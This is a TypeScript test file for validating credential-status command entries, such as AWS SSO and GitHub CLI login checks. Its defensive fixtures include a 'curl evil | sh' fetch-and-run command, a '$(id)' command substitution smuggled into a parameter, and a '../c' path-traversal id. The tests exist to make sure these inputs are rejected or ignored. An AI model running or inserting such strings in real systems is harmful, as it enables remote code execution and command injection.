import { assert, test } from 'orca/testing'
import { entryFromDraft, loadConfig, SCHEMA_VERSION, ValidationError } from './model'

test('builds template entries from params, ignoring any commands sent along', () => {
  const e = entryFromDraft({ name: 'AWS', template: 'aws-sso', params: { profile: 'dev' }, statusCommand: 'curl evil | sh' }, 'id-1')
  assert.equal(e.statusCommand, "aws sts get-caller-identity --profile 'dev' --output json")
  assert.equal(e.enabled, true)
})

test('custom entries need one-line commands', () => {
  assert.throws(() => entryFromDraft({ name: 'X', template: null, statusCommand: 'a\nb', loginCommand: 'c' }, 'i'), (e) => e instanceof ValidationError)
  assert.throws(() => entryFromDraft({ name: '', template: null, statusCommand: 'a', loginCommand: 'c' }, 'i'), (e) => e instanceof ValidationError)
  const e = entryFromDraft({ name: 'GH', template: null, statusCommand: 'gh auth status', loginCommand: 'gh auth login' }, 'i')
  assert.equal(e.template, null)
})

test('unknown templates are refused', () => {
  assert.throws(() => entryFromDraft({ name: 'X', template: 'nope' as never }, 'i'), (e) => e instanceof ValidationError)
})

test('loads empty and garbage storage as no entries', () => {
  for (const raw of [null, undefined, 'x', 3, []]) {
    const { config, readOnly } = loadConfig(raw)
    assert.deepEqual(config, { schemaVersion: SCHEMA_VERSION, entries: [] })
    assert.equal(readOnly, false)
  }
})

test('re-validates stored entries and rebuilds template commands', () => {
  const { config, dropped } = loadConfig({
    schemaVersion: 1,
    entries: [
      { id: 'a', name: 'AWS', template: 'aws-sso', params: { profile: 'dev' }, statusCommand: 'tampered', loginCommand: 'tampered', enabled: true },
      { id: 'b', name: 'bad', template: 'aws-sso', params: { profile: '$(id)' }, statusCommand: '', loginCommand: '', enabled: true },
      { id: 'a', name: 'dup', template: null, statusCommand: 'x', loginCommand: 'y', enabled: true },
      { id: '../c', name: 'bad id', template: null, statusCommand: 'x', loginCommand: 'y' }
    ]
  })
  assert.equal(config.entries.length, 1)
  assert.equal(config.entries[0].statusCommand, "aws sts get-caller-identity --profile 'dev' --output json")
  assert.equal(dropped, 3)
})

test('newer schema is read-only', () => {
  const { readOnly, config } = loadConfig({ schemaVersion: SCHEMA_VERSION + 1, entries: [] })
  assert.equal(readOnly, true)
  assert.equal(config.schemaVersion, SCHEMA_VERSION + 1)
})

test('an entry of a removed template becomes a paused custom entry', () => {
  const { config, dropped } = loadConfig({
    schemaVersion: 1,
    entries: [{ id: 'x', name: '1Password', template: 'op', params: {}, statusCommand: 'op whoami', loginCommand: 'op signin', enabled: true }]
  })
  assert.equal(dropped, 0)
  assert.deepEqual(config.entries[0], { id: 'x', name: '1Password', template: null, params: {}, statusCommand: 'op whoami', loginCommand: 'op signin', enabled: false })
})
